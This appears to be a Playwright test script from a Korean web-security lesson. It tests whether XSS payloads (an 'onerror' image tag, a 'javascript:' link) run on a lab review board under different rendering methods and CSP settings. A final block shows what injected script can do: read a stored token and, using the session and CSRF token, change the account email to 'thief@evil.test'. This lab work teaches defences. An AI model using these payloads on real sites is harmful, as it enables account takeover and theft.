// 후기에 스크립트를 섞어 넣어 봐요. 하는 일은 제목을 바꾸는 것뿐이에요. 마지막에만 이 시험 서버의 지어낸 메일을 바꿔요.
import { randomUUID } from 'node:crypto';
import { app, chromium, fresh, row, done } from './kit.mjs';
const password = randomUUID(), P = await app('ch19.Board', 'https=rent.example.test', `lab.password=${password}`), HOME = `https://rent.example.test:${P}`;
const b = await chromium(), c = await fresh(b), t = await c.newPage();
await t.goto(`${HOME}/login`); await t.fill('#username', 'u1'); await t.fill('#password', password); await t.click('button'); await t.waitForURL(u => !u.pathname.includes('/login'));
// #region marks
const TAG = '<img src=x onerror="document.title=\'돌았음\'">';
const LINK = "javascript:void(document.title='돌았음')";
// #endregion
const show = async (how, text, csp = '') => {
  await t.goto(`${HOME}/board?${new URLSearchParams({ how, text, csp })}`); if (how === 'href') await t.click('#a').catch(() => { });
  await t.waitForTimeout(250); return await t.title() === '돌았음' ? '돌았음' : '안 돌았음';
};
const W = [50, 20];
row(W, '후기를 화면에 그리는 방법', '후기 속 스크립트');
row(W, 'HTML에 그대로 이어 붙임', await show('raw', TAG)); row(W, 'HTML 글자로 바꿔서 붙임', await show('html', TAG)); row(W, '화면 코드에서 innerHTML로 넣음', await show('dom', TAG)); row(W, '화면 코드에서 textContent로 넣음', await show('text', TAG));
row(W, 'HTML 글자로 바꿔서 href에 넣음', await show('href', LINK));
console.log(''); row(W, '그대로 붙였지만 CSP가 있음', '후기 속 스크립트');
row(W, "script-src에 'unsafe-inline'", await show('raw', TAG, 'inline')); row(W, "script-src 'nonce-…'", await show('raw', TAG, 'nonce')); row(W, "innerHTML + script-src 'nonce-…'", await show('dom', TAG, 'nonce'));

// #region stolen
/** 스크립트가 한 번 돌면 할 수 있는 일. 우리 페이지의 이름으로 움직여요. */
const inside = async () => {
  const token = localStorage.getItem('at');                       // 저장소의 토큰
  const cookie = document.cookie.includes('JSESSIONID');          // HttpOnly 쿠키
  const _csrf = document.querySelector('meta[name=_csrf]').content;
  const body = new URLSearchParams({ to: 'thief@evil.test', _csrf });
  const r = await fetch('/mail', { method: 'POST', body });  // 쿠키는 저절로 붙어요
  return { token: token !== null, cookie, changed: r.ok };
};
// #endregion
await t.goto(`${HOME}/board?${new URLSearchParams({ how: 'text', text: 'hi' })}`); const got = await t.evaluate(inside);
console.log(''); row(W, '스크립트가 돈 다음에 해 본 일', '결과'); row(W, 'localStorage의 토큰 읽기', got.token ? '읽음' : '못 읽음'); row(W, 'HttpOnly 세션 쿠키 읽기', got.cookie ? '읽음' : '못 읽음'); row(W, '그 쿠키로 알림 메일 바꾸기', got.changed && (await t.goto(`${HOME}/mail`), await t.innerText('body')).includes('thief') ? '바뀜' : '안 바뀜');
await done();
